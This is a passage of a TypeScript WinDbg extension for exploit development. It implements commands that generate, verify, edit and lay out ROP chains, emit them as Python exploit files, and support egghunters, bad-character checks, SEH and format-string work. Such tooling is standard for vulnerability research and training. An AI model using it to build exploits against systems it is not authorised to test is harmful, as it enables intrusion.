        Return: retGadgetAddr !== undefined ? hex32(retGadgetAddr) : "placeholder",
      },
    ];
    renderRows("Exploit Builder", rows);
    setResult({
      command: "rop.generate",
      args: { ...options, resolvedApi: strategyName },
      success: (chainPlan?.success ?? false) && allErrors.length === 0,
      findings: [{ python: pythonLines, chain: chainPlan, encode: encodeResult }],
      warnings: allWarnings,
      errors: allErrors,
    });
    if (chainPlan?.success && chainPlan.steps.length > 0) {
      lastGeneratedProofInput = { chain: chainPlan.steps, corpus: currentRopCorpus, api: strategyName };
    }
    emitNextSteps("rop.generate", chainPlan?.success ?? false);
    return toDxResult("Exploit Builder", rows);
  };

  const executeRopProve = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.prove");
    const controller = new ProofController({
      adapter: new WinDbgProofAdapter(),
      store: proofSessionStore,
      getDefaultInput: () => lastGeneratedProofInput,
      getCorpus: () => currentRopCorpus,
      writeText: writeProofText,
    });
    const options = args.length === 0
      ? undefined
      : isPlainObject(args[0])
        ? args[0]
        : typeof args[0] === "string"
          ? { [/^(status|cancel|history|export)$/i.test(args[0]) ? "action" : "mode"]: args[0], orphans: args[1], path: args[2] }
          : {};
    const outcome = controller.execute(options);
    const rows: Array<Record<string, string>> = [];
    if (outcome.error) {
      rows.push({ Error: outcome.error });
    } else if (outcome.history) {
      for (const session of outcome.history) {
        rows.push({
          Session: session.id,
          State: session.state,
          Execution: session.executionStatus,
          Objective: session.objectiveStatus,
          Checkpoint: `${session.checkpointIndex}/${session.plan.checkpoints.length}`,
        });
      }
      if (rows.length === 0) rows.push({ Session: "none", State: "IDLE", Execution: "UNVERIFIED", Objective: "UNVERIFIED", Checkpoint: "0/0" });
    } else if (outcome.session) {
      const session = outcome.session;
      rows.push({
        Session: session.id,
        State: session.state,
        Execution: session.executionStatus,
        Objective: session.objectiveStatus,
        Checkpoint: `${session.checkpointIndex}/${session.plan.checkpoints.length}`,
        Next: session.ownedBreakpoint ? `0x${session.ownedBreakpoint.address.toString(16).toUpperCase().padStart(8, "0")}` : "none",
        Reason: session.objectiveReason,
      });
    } else if (outcome.orphanResults) {
      for (const result of outcome.orphanResults) rows.push({ Session: "orphan", State: result.status, Execution: "UNVERIFIED", Objective: "UNVERIFIED", Checkpoint: "n/a" });
    }
    renderRows("ROP Proof", rows);
    const errors = outcome.error ? [outcome.error] : [];
    setResult({
      command: "rop.prove",
      args: options ?? {},
      success: outcome.success,
      findings: [outcome],
      warnings: outcome.session?.executionStatus === "UNVERIFIED" ? ["Execution remains UNVERIFIED."] : [],
      errors,
    });
    return toDxResult("ROP Proof", rows);
  };

  // ── rop.verify ─────────────────────────────────────────────────────────

  const executeRopVerify = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.verify");
    }

    const options = isPlainObject(args[0])
      ? args[0]
      : { chain: typeof args[0] === "string" ? args[0] : undefined, badchars: args[1], api: args[2] };
    const badchars = parseBadcharsOption(options.badchars ?? (lastResult?.args as Record<string, unknown> | undefined)?.badchars);

    // Determine the chain to verify: manual chain string, or last rop.generate result
    let steps: import("./rop/chain").ChainStep[];
    let sourceLabel: string;

    if (typeof options.chain === "string" && options.chain.trim().length > 0) {
      steps = parseManualChain(options.chain);
      sourceLabel = `manual chain (${steps.length} DWORDs)`;
    } else if (
      lastResult?.command === "rop.generate" &&
      lastResult.success &&
      lastResult.findings.length > 0
    ) {
      const genResult = lastResult.findings[0] as Record<string, unknown>;
      const chainPlan = genResult.chain as { steps: import("./rop/chain").ChainStep[] } | undefined;
      if (chainPlan?.steps && chainPlan.steps.length > 0) {
        steps = chainPlan.steps;
        sourceLabel = `last rop.generate result (${steps.length} DWORDs)`;
      } else {
        const rows = [{ Error: "Last rop.generate did not produce a complete chain. Supply a manual chain or re-run rop.generate." }];
        renderRows("Chain Verifier", rows);
        return toDxResult("Chain Verifier", rows);
      }
    } else {
      const rows = [{ Error: "No chain to verify. Run rop.generate first, or pass {chain: \"ADDR1 ADDR2 ...\"}" }];
      renderRows("Chain Verifier", rows);
      return toDxResult("Chain Verifier", rows);
    }

    const api_name = options.api
      ? String(options.api)
      : lastResult?.command === "rop.generate"
        ? String((lastResult.args as Record<string, unknown>)?.resolvedApi ?? "") || undefined
        : undefined;
    const report: VerificationReport = verifyChain({
      steps,
      badchars,
      api: api_name,
      corpus: currentRopCorpus ?? undefined,
      expectedArgCount: options.expectedArgCount ? Number(options.expectedArgCount) : undefined,
    });

    // ── Format output ──────────────────────────────────────────────────
    out.section(`Chain Verifier — ${sourceLabel}`);

    // Static report
    out.section("Static Analysis");
    out.info(`DWORDs: ${report.static.dwordCount}  |  Stack: ${report.static.totalStackBytes} bytes  |  Alignment: ${report.static.alignment}`);

    if (report.static.badcharHits.length > 0) {
      out.error(`Bad character violations: ${report.static.badcharHits.length}`);
      for (const hit of report.static.badcharHits) {
        out.error(`  [${hit.stepIndex}] ${hit.dwordHex} — byte ${hit.bytePosition} = 0x${hit.byte.toString(16).padStart(2, "0")} @ offset ${hit.byteOffset} — ${hit.comment}`);
      }
    } else if (badchars.length > 0) {
      out.info("Bad characters: CLEAN — no violations found");
    }

    if (report.static.unresolvedPlaceholders.length > 0) {
      out.warn(`Unresolved placeholders: ${report.static.unresolvedPlaceholders.length}`);
      for (const p of report.static.unresolvedPlaceholders) {
        out.warn(`  [${p.stepIndex}] ${p.placeholder} @ offset ${p.byteOffset} — ${p.comment}`);
      }
    }

    if (report.static.frameCheck) {
      const fc = report.static.frameCheck;
      if (fc.status === "ok") {
        out.info(`Frame check: ${fc.detail}`);
      } else if (fc.status === "not_checked") {
        out.warn(`Frame check: ${fc.detail}`);
      } else if (fc.status === "unknown_api") {
        out.warn(`Frame check: ${fc.detail}`);
      } else {
        out.error(`Frame check FAILED: ${fc.detail}`);
      }
    }

    for (const a of report.static.assumptions) {
      out.info(`  Assumption: ${a}`);
    }

    // Runtime trace
    out.section("Runtime Trace");
    if (!report.runtime.available) {
      out.warn(report.runtime.reason ?? "Runtime trace unavailable");
    } else {
      // DWORD-by-DWORD trace table
      out.info("ESP+Off  | DWORD      | Action                                           | Side Effects");
      out.info("---------|------------|--------------------------------------------------|---------------------------");
      for (const t of report.runtime.trace) {
        const espCol = `ESP+${t.espOffset.toString(16).padStart(4, "0").toUpperCase()}`;
        const effects = t.sideEffects.length > 0 ? t.sideEffects.join("; ") : "";
        out.info(`${espCol.padEnd(9)}| ${t.dwordHex.padEnd(11)}| ${t.action.substring(0, 49).padEnd(49)}| ${effects}`);
        for (const note of t.notes) {
          out.info(`         |            |   ${note}`);
        }
      }

      // Register state at end
      out.section("Final Register State");
      const regs = report.runtime.finalRegisters;
      const regOrder = ["eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"];
      for (const reg of regOrder) {
        if (regs[reg] !== undefined && regs[reg] !== "?") {
          out.info(`  ${reg.toUpperCase()} = ${regs[reg]}`);
        }
      }

      // Register clobber warnings
      if (report.runtime.registerClobbers.length > 0) {
        out.section("Register Clobber Warnings");
        for (const c of report.runtime.registerClobbers) {
          out.warn(`  ${c}`);
        }
      }

      // Semantic model gaps — gadgets the semantic engine (the authority on
      // gadget effects) could not fully model, so the hand-trace above may be
      // optimistic for those steps. Surfaced prominently, not buried in notes.
      if (report.runtime.semanticGaps.length > 0) {
        out.section("Semantic Model Gaps");
        for (const gapNote of report.runtime.semanticGaps) {
          out.warn(`  ${gapNote}`);
        }
      }

      for (const a of report.runtime.assumptions) {
        out.info(`  Assumption: ${a}`);
      }
    }

    // Summary row — three-state: PASS (all checks ran and passed),
    // INCOMPLETE (checks clean but frame not validated), FAIL (a check failed)
    const hasNotChecked = report.static.frameCheck?.status === "not_checked";
    const staticStatus = !report.static.valid ? "FAIL"
      : hasNotChecked ? "INCOMPLETE"
      : "PASS";
    const runtimeStatus = report.runtime.available
      ? (report.runtime.registerClobbers.length > 0 || report.runtime.semanticGaps.length > 0 ? "WARN" : "OK")
      : "N/A";

    const rows = [{
      Source: sourceLabel,
      DWORDs: String(report.static.dwordCount),
      Stack: `${report.static.totalStackBytes} bytes`,
      Badchars: report.static.badcharHits.length > 0
        ? `${report.static.badcharHits.length} VIOLATION(S)`
        : badchars.length > 0 ? "clean" : "not checked",
      Placeholders: String(report.static.unresolvedPlaceholders.length),
      Static: staticStatus,
      Runtime: runtimeStatus,
    }];
    renderRows("Chain Verifier", rows);
    setResult({
      command: "rop.verify",
      args: options,
      success: report.static.valid && !hasNotChecked,
      findings: [report],
      warnings: report.static.badcharHits.map(h => `Badchar 0x${h.byte.toString(16).padStart(2, "0")} in ${h.dwordHex} at step ${h.stepIndex}`),
      errors: [],
    });
    emitNextSteps("rop.verify", report.static.valid);
    return toDxResult("Chain Verifier", rows);
  };

  // ── rop.corpus.rescan ──────────────────────────────────────────────────
  const executeCorpusRescan = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.corpus.rescan");
    if (corpusModules.length === 0) {
      const rows = [{ Error: "No modules to rescan. Run rop.scan_live first to build a corpus." }];
      renderRows("Corpus Rescan", rows);
      setResult({ command: "rop.corpus.rescan", args: {}, success: false, findings: [], warnings: [], errors: ["No modules to rescan."] });
      return toDxResult("Corpus Rescan", rows);
    }
    const requestedModules = typeof args[0] === "string"
      ? args[0].split(/[\s,]+/).filter(Boolean)
      : Array.isArray(args[0]) ? (args[0] as string[]).map(String).filter(Boolean) : undefined;
    const modulesToScan = requestedModules ?? corpusModules.map((m) => m.name);
    out.section("Corpus Rescan");
    out.info(`Rescanning ${modulesToScan.length} module(s): ${modulesToScan.join(", ")}`);
    return scanLiveCorpus(
      modulesToScan,
      { badchars: corpusBadchars && corpusBadchars.length > 0 ? [...corpusBadchars] : undefined },
      false,
    );
  };

  // ── rop.equiv ─────────────────────────────────────────────────────────
  const executeRopEquiv = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.equiv");
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("Value Recipes", rows);
      setResult({ command: "rop.equiv", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("Value Recipes", rows);
    }
    const equivStale = staleCorpusGuard("Value Recipes", "rop.equiv");
    if (equivStale) return equivStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : { register: args[0], value: args[1], badchars: args[2], preserve: args[3] };
    const register = typeof options.register === "string" ? options.register.trim().toLowerCase() : "eax";
    const value = options.value !== undefined ? Number(options.value) >>> 0 : 0;
    const badchars = parseBadcharsOption(options.badchars);
    const preserve = Array.isArray(options.preserve)
      ? options.preserve.filter((v): v is string => typeof v === "string")
      : typeof options.preserve === "string" ? options.preserve.split(/[\s,]+/).filter(Boolean) : [];

    const recipes = solveAllRecipes(
      currentRopCorpus,
      register,
      value,
      badchars,
      preserve,
      buildStableAddressPredicate(),
    );

    out.section(`Value Recipes: ${register.toUpperCase()} = ${hex32(value)}`);
    if (recipes.length === 0) {
      out.warn("No viable recipe found for this value/register/badchar combination.");
    }
    const rows: Array<Record<string, string>> = recipes.map((recipe, i) => {
      const gadgetAddrs = recipe.steps
        .filter((s) => s.kind === "gadget" && s.address !== undefined)
        .map((s) => hex32(s.address!))
        .join(" → ");
      return {
        "#": `${i + 1}`,
        Recipe: recipe.recipe,
        Stack: `${recipe.stackBytes}`,
        Scratch: recipe.scratchRegister ?? "-",
        Clobbers: recipe.clobbers.join(", "),
        Gadgets: gadgetAddrs,
      };
    });
    if (rows.length === 0) rows.push({ "#": "", Recipe: "none", Stack: "", Scratch: "", Clobbers: "", Gadgets: "" });

    for (const recipe of recipes) {
      out.info(`── ${recipe.recipe} (${recipe.stackBytes} bytes) ──`);
      for (const step of recipe.steps) {
        const word = step.kind === "gadget"
          ? hex32(step.address!)
          : step.placeholder ?? hex32(step.value!);
        out.print(`  ${word}  # ${step.comment}`);
      }
    }

    renderRows("Value Recipes", rows);
    setResult({
      command: "rop.equiv",
      args: { register, value: hex32(value), badchars, preserve },
      success: recipes.length > 0,
      findings: recipes,
      warnings: [],
      errors: [],
    });
    return toDxResult("Value Recipes", rows);
  };

  // ── rop.build ─────────────────────────────────────────────────────────
  const executeRopBuild = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.build");
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Build", rows);
      setResult({ command: "rop.build", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP Build", rows);
    }
    const buildStale = staleCorpusGuard("ROP Build", "rop.build");
    if (buildStale) return buildStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : { api: args[0], module: args[1], badchars: args[2], path: args[3] };
    const badchars = parseBadcharsOption(options.badchars);
    const outputPath = typeof options.path === "string" ? options.path.trim() : undefined;
    const entrySkew = Number(options.entrySkew ?? 0);

    // Delegate to rop.generate which already implements the full pipeline.
    const genResult = executeRopGenerate({
      ...options,
      badchars,
      entrySkew,
    });

    // If a path was given and the generate succeeded, write the Python output to file.
    if (outputPath && lastResult?.success && lastResult.findings.length > 0) {
      const findings = lastResult.findings[0] as Record<string, unknown>;
      const python = findings.python as string[] | undefined;
      if (python && python.length > 0) {
        try {
          writeProofText(outputPath, python.join("\n") + "\n");
          out.info(`Python exploit written to: ${outputPath}`);
        } catch (err) {
          out.warn(`Failed to write file: ${err instanceof Error ? err.message : String(err)}`);
        }
      }
    }

    emitNextSteps("rop.build", lastResult?.success ?? false);
    return genResult;
  };

  // ── rop.chain_edit ────────────────────────────────────────────────────
  const executeRopChainEdit = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.chain_edit");
    const options = isPlainObject(args[0])
      ? args[0]
      : { step: args[0], address: args[1] };
    const stepIndex = Number(options.step);
    const newAddress = Number(options.address);
    if (!Number.isFinite(stepIndex) || !Number.isFinite(newAddress)) {
      const rows = [{ Status: "ERROR", Detail: "Usage: rop.chain_edit(stepIndex, newGadgetAddress). Both must be numeric." }];
      renderRows("ROP Chain Edit", rows);
      return toDxResult("ROP Chain Edit", rows);
    }

    if (!lastResult || !(lastResult.command === "rop.generate" || lastResult.command === "rop.chain_edit") || !lastResult.success || lastResult.findings.length === 0) {
      const rows = [{ Status: "ERROR", Detail: "No prior rop.generate or rop.chain_edit result to edit. Run rop.generate first." }];
      renderRows("ROP Chain Edit", rows);
      return toDxResult("ROP Chain Edit", rows);
    }
    const genFindings = lastResult.findings[0] as Record<string, unknown>;
    const chainPlan = genFindings.chain as { steps: import("./rop/chain").ChainStep[]; success: boolean } | undefined;
    if (!chainPlan || !chainPlan.steps || chainPlan.steps.length === 0) {
      const rows = [{ Status: "ERROR", Detail: "Last rop.generate produced no chain steps." }];
      renderRows("ROP Chain Edit", rows);
      return toDxResult("ROP Chain Edit", rows);
    }
    if (stepIndex < 0 || stepIndex >= chainPlan.steps.length) {
      const rows = [{ Status: "ERROR", Detail: `Step index ${stepIndex} out of range (0..${chainPlan.steps.length - 1}).` }];
      renderRows("ROP Chain Edit", rows);
      return toDxResult("ROP Chain Edit", rows);
    }
    const oldStep = chainPlan.steps[stepIndex];
    if (oldStep.kind !== "gadget") {
      const rows = [{ Status: "ERROR", Detail: `Step ${stepIndex} is a value slot ("${oldStep.comment}"), not a gadget. Use a gadget step index.` }];
      renderRows("ROP Chain Edit", rows);
      return toDxResult("ROP Chain Edit", rows);
    }

    const oldAddress = oldStep.address;
    const oldComment = oldStep.comment;
    chainPlan.steps[stepIndex] = { ...oldStep, address: BigInt(newAddress >>> 0) };

    // Look up new gadget in corpus for label and side effects
    let newComment = oldStep.comment;
    const editWarnings: string[] = [];
    let newGadgetEffectsInfo: { clobbers: string[]; safe: boolean; reason?: string } | undefined;
    if (currentRopCorpus) {
      const newGadget = currentRopCorpus.gadgets.find((g) => g.locations.some((loc) => loc.virtualAddress === (newAddress >>> 0)));
      if (newGadget) {
        const seq = newGadget.instructions.map((i) => i.normalizedText || i.originalText).join(" ; ");
        newComment = seq;
        chainPlan.steps[stepIndex].comment = newComment;
        const effects = gadgetEffects(newGadget);
        newGadgetEffectsInfo = effects;
        if (!effects.safe) editWarnings.push(`New gadget is unsafe: ${effects.reason}`);
        if (effects.clobbers.length > 0) editWarnings.push(`New gadget clobbers: ${effects.clobbers.join(", ")}`);
      } else {
        editWarnings.push("New address not found in corpus — cannot verify side effects.");
      }
    }

    // Badchar check
    const badchars = corpusBadchars ?? [];
    const newAddrSafe = badchars.length > 0 ? dwordIsByteSafe(BigInt(newAddress >>> 0), badchars) : true;
    if (!newAddrSafe) editWarnings.push("New gadget address contains badchar bytes!");

    // Re-emit Python
    const pythonLines = formatChainPython(chainPlan);

    // Update lastResult findings with the edited chain
    const newFindings = { ...genFindings, chain: chainPlan, python: pythonLines };
    lastResult.findings[0] = newFindings;

    const rows: Array<Record<string, string>> = [
      {
        Status: "EDITED",
        Step: String(stepIndex),
        OldAddress: oldAddress !== undefined ? hex32(oldAddress) : "?",
        NewAddress: hex32(BigInt(newAddress >>> 0)),
        OldSequence: oldComment,
        NewSequence: newComment,
        AddrSafe: newAddrSafe ? "ok" : "BAD",
        ChainSteps: `${chainPlan.steps.length} total`,
      },
    ];
    renderRows("ROP Chain Edit", rows);
    for (const w of editWarnings) out.warn(w);
    setResult({ command: "rop.chain_edit", args: { step: stepIndex, address: newAddress }, success: true, findings: [newFindings], warnings: editWarnings, errors: [] });
    return toDxResult("ROP Chain Edit", rows);
  };

  // ── rop.memory_plan ────────────────────────────────────────────────
  const executeRopMemoryPlan = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.memory_plan");
    const options = isPlainObject(args[0]) ? args[0] : { base: args[0] };
    const baseOffset = Number(options.base ?? 0);

    // Accept chain from last generate, chain_edit, or verify result
    let steps: import("./rop/chain").ChainStep[] | undefined;
    let sourceLabel = "none";
    if (lastResult?.command === "rop.generate" || lastResult?.command === "rop.chain_edit") {
      const findings = lastResult.findings[0] as Record<string, unknown> | undefined;
      const chain = findings?.chain as { steps: import("./rop/chain").ChainStep[]; success?: boolean } | undefined;
      if (chain?.steps && chain.steps.length > 0) {
        steps = chain.steps;
        sourceLabel = lastResult.command;
      }
    }
    if (!steps) {
      const rows = [{ Status: "ERROR", Detail: "No chain available. Run rop.generate or rop.build first." }];
      renderRows("ROP Memory Plan", rows);
      return toDxResult("ROP Memory Plan", rows);
    }

    const badchars = corpusBadchars ?? [];
    const rows: Array<Record<string, string>> = [];

    for (let i = 0; i < steps.length; i++) {
      const step = steps[i];
      const offset = baseOffset + i * 4;
      const offsetHex = `+0x${offset.toString(16).padStart(4, "0").toUpperCase()}`;

      let hexValue: string;
      let role: string;
      if (step.kind === "gadget") {
        hexValue = step.address !== undefined ? hex32(step.address) : "????????";
        role = "gadget";
      } else if (step.placeholder) {
        hexValue = step.placeholder;
        role = "placeholder";
      } else {
        hexValue = step.value !== undefined ? hex32(BigInt(step.value >>> 0)) : "????????";
        const comment = (step.comment ?? "").toLowerCase();
        if (comment.includes("junk") || comment.includes("side effect")) role = "filler";
        else if (comment.includes("padding") || comment.includes("ret ")) role = "retN pad";
        else role = "value";
      }

      let safe = "—";
      if (badchars.length > 0 && step.kind === "gadget" && step.address !== undefined) {
        safe = dwordIsByteSafe(step.address, badchars) ? "ok" : "BAD";
      } else if (badchars.length > 0 && step.kind === "value" && step.value !== undefined && !step.placeholder) {
        safe = dwordIsByteSafe(BigInt(step.value >>> 0), badchars) ? "ok" : "BAD";
      }

      rows.push({
        "#": String(i),
        Offset: offsetHex,
        Hex: hexValue,
        Role: role,
        Badchar: safe,
        Comment: step.comment,
      });
    }

    const totalBytes = steps.length * 4;
    out.section("ROP Memory Plan");
    out.info(`Source: ${sourceLabel} | ${steps.length} DWORDs | ${totalBytes} bytes (0x${totalBytes.toString(16).toUpperCase()})`);
    if (baseOffset !== 0) out.info(`Base offset: +0x${baseOffset.toString(16).toUpperCase()}`);
    const keys = ["#", "Offset", "Hex", "Role", "Badchar", "Comment"];
    out.table(keys.map((k) => ({ key: k, header: k })), rows);
    const badCount = rows.filter((r) => r.Badchar === "BAD").length;
    if (badCount > 0) out.warn(`${badCount} DWORD(s) contain badchar bytes.`);

    setResult({ command: "rop.memory_plan", args: { base: baseOffset }, success: true, findings: rows, warnings: badCount > 0 ? [`${badCount} DWORD(s) contain badchar bytes.`] : [], errors: [] });
    return toDxResult("ROP Memory Plan", rows);
  };

  for (const command of registry.getAll()) {
    api[command.name] = (...args: unknown[]) => {
      return invoke(command.name, args);
    };
  }

  api.rop = {
    find: (...args: unknown[]) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.find");
      }
      return invoke("rop", args);
    },
    scan: executeRopScan,
    scan_live: executeRopScanLive,
    corpus: {
      export: executeCorpusExport,
      report: executeCorpusReport,
      import: executeCorpusImport,
      validate: executeCorpusValidate,
      lookup: executeCorpusLookup,
      rescan: executeCorpusRescan,
    },
    query: executeRopQuery,
    capabilities: executeRopCapabilities,
    plan: executeRopPlan,
    emit: executeRopEmit,
    synthesize: executeRopSynthesize,
    export: executeRopExport,
    pivots: executeRopPivots,
    chain: executeRopChain,
    construct: executeRopConstruct,
    setup: executeRopSetup,
    chain_vp: executeRopChainVp,
    chain_wpm: executeRopChainWpm,
    chain_va: executeRopChainVa,
    frame_vp: executeRopFrameVp,
    frame_wpm: executeRopFrameWpm,
    frame_va: executeRopFrameVa,
    frame_write: executeRopFrameWrite,
    slot_call: executeRopSlotCall,
    api_plan: executeRopApiPlan,
    api_build: executeRopApiBuild,
    generate: executeRopGenerate,
    verify: executeRopVerify,
    prove: executeRopProve,
    equiv: executeRopEquiv,
    build: executeRopBuild,
    gadget_info: executeRopGadgetInfo,
    chain_edit: executeRopChainEdit,
    memory_plan: executeRopMemoryPlan,
  };
  api.leak = {
    classify: (...args: unknown[]) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("leak.classify");
      return invoke("leak_classify", args);
    },
    scan: (...args: unknown[]) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("leak.scan");
      return invoke("leak_scan", args);
    },
    analyze: (...args: unknown[]) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("leak.analyze");
      return invoke("leak_analyze", args);
    },
    base: (...args: unknown[]) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("leak.base");
      return invoke("leak_base", args);
    },
  };
  api.rop_find = (...args: unknown[]) => invoke("rop", args);

  api.exploit = {
    state: executeExploitState,
    clear: executeExploitClear,
  };

  api.pattern = {
    create: (...args: unknown[]) => invoke("pattern_create", args),
    offset: (...args: unknown[]) => invoke("pattern_offset", args),
  };
  api.seh = {
    visualize: (...args: unknown[]) => invoke("seh", args),
  };
  api.fmt = {
    build: (...args: unknown[]) => invoke("fmt_build", args),
    offset: (...args: unknown[]) => invoke("fmt_offset", args),
    inspect: (...args: unknown[]) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("fmt.inspect");
      return invoke("fmt_inspect", args);
    },
  };
  api.str = {
    read: (...args: unknown[]) => {
      invoke("str_read", args.length === 0 ? args : [commandAddress(args[0]), ...args.slice(1)]);
      return lastResult?.findings[0];
    },
    find: (...args: unknown[]) => {
      invoke("str_find", args);
      return lastResult?.findings;
    },
    refs: (...args: unknown[]) => {
      const target = typeof args[0] === "string" && /^(0x)?[0-9a-f`]+$/i.test(args[0].trim())
        ? commandAddress(args[0])
        : args[0];
      invoke("str_refs", args.length === 0 ? args : [target, ...args.slice(1)]);
      return lastResult?.findings;
    },
    bytes: (...args: unknown[]) => {
      invoke("str_bytes", args);
      return lastResult?.findings[0];
    },
  };

  api.last_result = () => lastResult;
  api.version = (...args: unknown[]) => {
    if (args.length === 1 && args[0] === "help") {
      return invoke("version", args);
    }
    invoke("version", []);
    return getVersionInfo();
  };
  api.last_summary = () => {
    if (!lastResult) {
      return {
        success: false,
        command: "",
        warnings: 0,
        errors: 0,
        findings: 0,
      };
    }
    return {
      success: lastResult.success,
      command: lastResult.command,
      warnings: lastResult.warnings.length,
      errors: lastResult.errors.length,
      findings: lastResult.findings.length,
    };
  };
  api.clear_last_result = () => {
    lastResult = undefined;
    return true;
  };

  api.sc = sc;

  const analysisAddress = (value: unknown): bigint => {
    if (typeof value === "bigint" && value >= BigInt(0)) return value;
    if (typeof value === "number" && Number.isInteger(value) && value >= 0) return BigInt(value);
    if (typeof value === "string" && /^(0x)?[0-9a-f`]+$/i.test(value.trim())) {
      return BigInt(`0x${value.trim().replace(/^0x/i, "").replace(/`/g, "")}`);
    }
    throw new Error("Address must be a non-negative integer, bigint, or hex string.");
  };

  const commandAddress = (value: unknown): number | string => {
    const address = analysisAddress(value);
    return address <= BigInt(Number.MAX_SAFE_INTEGER) ? Number(address) : `0x${address.toString(16)}`;
  };
  api.memory = (address: unknown) => {
    invoke("memory", [commandAddress(address)]);
    return lastResult?.findings[0];
  };
  api.can_execute = (address: unknown) => {
    const evidence = (api.memory as (value: unknown) => { executable?: boolean | null } | undefined)(address);
    return evidence?.executable ?? null;
  };
  api.landing = (address?: unknown) => {
    invoke("landing", address === undefined ? [] : [commandAddress(address)]);
    const evidence = lastResult?.findings[0] as SerializedLandingEvidence | undefined;
    return evidence ? toDxResult("Landing Evidence", landingDxRows(evidence)) : undefined;
  };
  api.math = (...args: unknown[]) => {
    invoke("math", args);
    return lastResult?.findings[0];
  };

  return api;
}

function parseScanLivePositionalArgs(args: unknown[]): Record<string, unknown> {
  const result: Record<string, unknown> = { module: args[0] };
  result.badchars = parseHexByteList(args[1]);
  // Stable DX positional form: module, badchars, append, maxPerPattern,
  // maxInstructionsPerGadget. Retain the legacy numeric third argument.
  if (typeof args[2] === "number") {
    result.maxPerPattern = args[2];
    result.append = args[3];
    result.maxInstructionsPerGadget = args[4];
  } else {
    result.append = args[2];
    result.maxPerPattern = args[3];
    result.maxInstructionsPerGadget = args[4];
  }
  result.maxBackwardGadgets = args[5];
  return result;
}

function isPlainObject(value: unknown): value is Record<string, unknown> {
  return typeof value === "object" && value !== null && !Array.isArray(value);
}

function parseRegisterList(value: unknown): string[] {
  const raw = Array.isArray(value)
    ? value.map((v) => String(v))
    : typeof value === "string"
      ? value.split(/[,\s]+/)
      : [];
  return raw.map((r) => r.trim().toLowerCase()).filter((r) => r.length > 0);
}

function parseRegisterTargets(value: unknown): Record<string, number> {
  const targets: Record<string, number> = {};
  // Object form (programmatic / SDK use): {edi: 0x10001000, ebx: 0x40}
  if (isPlainObject(value)) {
    for (const [key, raw] of Object.entries(value as Record<string, unknown>)) {
      const n = Number(raw);
      if (Number.isFinite(n)) targets[key.trim().toLowerCase()] = n >>> 0;
    }
    return targets;
  }
  // String form (WinDbg dx-friendly): "edi=0x10001000 ebx=0x40" (= or :, any of space/comma/semicolon)
  if (typeof value === "string") {
    for (const pair of value.split(/[\s,;]+/).filter((p) => p.length > 0)) {
      const match = /^([a-zA-Z]+)\s*[=:]\s*(.+)$/.exec(pair);
      if (!match) continue;
      const reg = match[1].trim().toLowerCase();
      const raw = match[2].trim();
      const n = /^0x[0-9a-fA-F]+$/.test(raw) ? parseInt(raw, 16) : Number(raw);
      if (Number.isFinite(n)) targets[reg] = n >>> 0;
    }
  }
  return targets;
}

function parseHexByteList(value: unknown): number[] | unknown {
  if (Array.isArray(value)) {
    return value;
  }
  if (typeof value !== "string") {
    return value;
  }
  const tokens = value.split(/[,\s]+/).filter((token) => token.length > 0);
  if (tokens.length === 0) {
    return [];
  }
  const parsed: number[] = [];
  for (const token of tokens) {
    if (/^[0-9a-fA-F]{2}$/.test(token)) {
      parsed.push(parseInt(token, 16));
      continue;
    }

    if (/^[0-9a-fA-F]+$/.test(token) && token.length % 2 === 0) {
      for (let i = 0; i < token.length; i += 2) {
        parsed.push(parseInt(token.slice(i, i + 2), 16));
      }
      continue;
    }

    return value;
  }
  return parsed;
}

export function normalizeInvocation(commandName: string, args: unknown[]): Record<string, unknown> {
  if (args.length === 0 || (args.length === 1 && args[0] === undefined)) {
    return {};
  }

  if (args.length === 1 && isPlainObject(args[0])) {
    return args[0];
  }

  switch (commandName) {
    case "help":
      return { command: args[0], mode: args[1] };
    case "pattern_create":
      return { length: args[0], type: args[1] };
    case "pattern_offset":
      return { value: args[0], type: args[1] };
    case "badchars":
      return { address: args[0], exclude: parseHexByteList(args[1]) };
    case "badchar_array":
      return { exclude: parseHexByteList(args[0]) };
    case "badchar_find":
      return {
        address: args[0],
        exclude: parseHexByteList(args[1]),
        windowBytes: args[2],
        minRun: args[3],
      };
    case "egghunter":
      return { tag: args[0], mode: args[1], wow64: args[2], badchars: parseHexByteList(args[3]) };
    case "exploit":
      return { mode: args[0], tag: args[1], offset: args[2], address: args[3] };
    case "modules":
      return { filter: args[0] };
    case "code_caves":
      return { module: args[0], minSize: args[1], maxResults: args[2], badChars: args[3], capability: args[4] };
    case "math":
      return { value: args[0], bits: args[1] };
    case "str_read":
      return { address: args[0], max: args[1], encoding: args[2] };
    case "str_find":
      return { text: args[0], module: args[1], encoding: args[2], maxResults: args[3] };
    case "str_refs":
      return { target: args[0], module: args[1], encoding: args[2], maxResults: args[3] };
    case "str_bytes":
      return { text: args[0], encoding: args[1], terminator: args[2], exclude: parseHexByteList(args[3]) };
    case "rop":
    case "rop_suggest":
    case "pivots":
    case "retn":
    case "add_esp":
      return commandName === "rop_suggest"
        ? {
            module: args[0],
            maxResults: args[1],
            executableOnly: args[2],
            mode: args[3],
            engine: args[4],
          }
        : {
            module: args[0],
            maxResults: args[1],
            executableOnly: args[2],
            mode: args[3],
          };
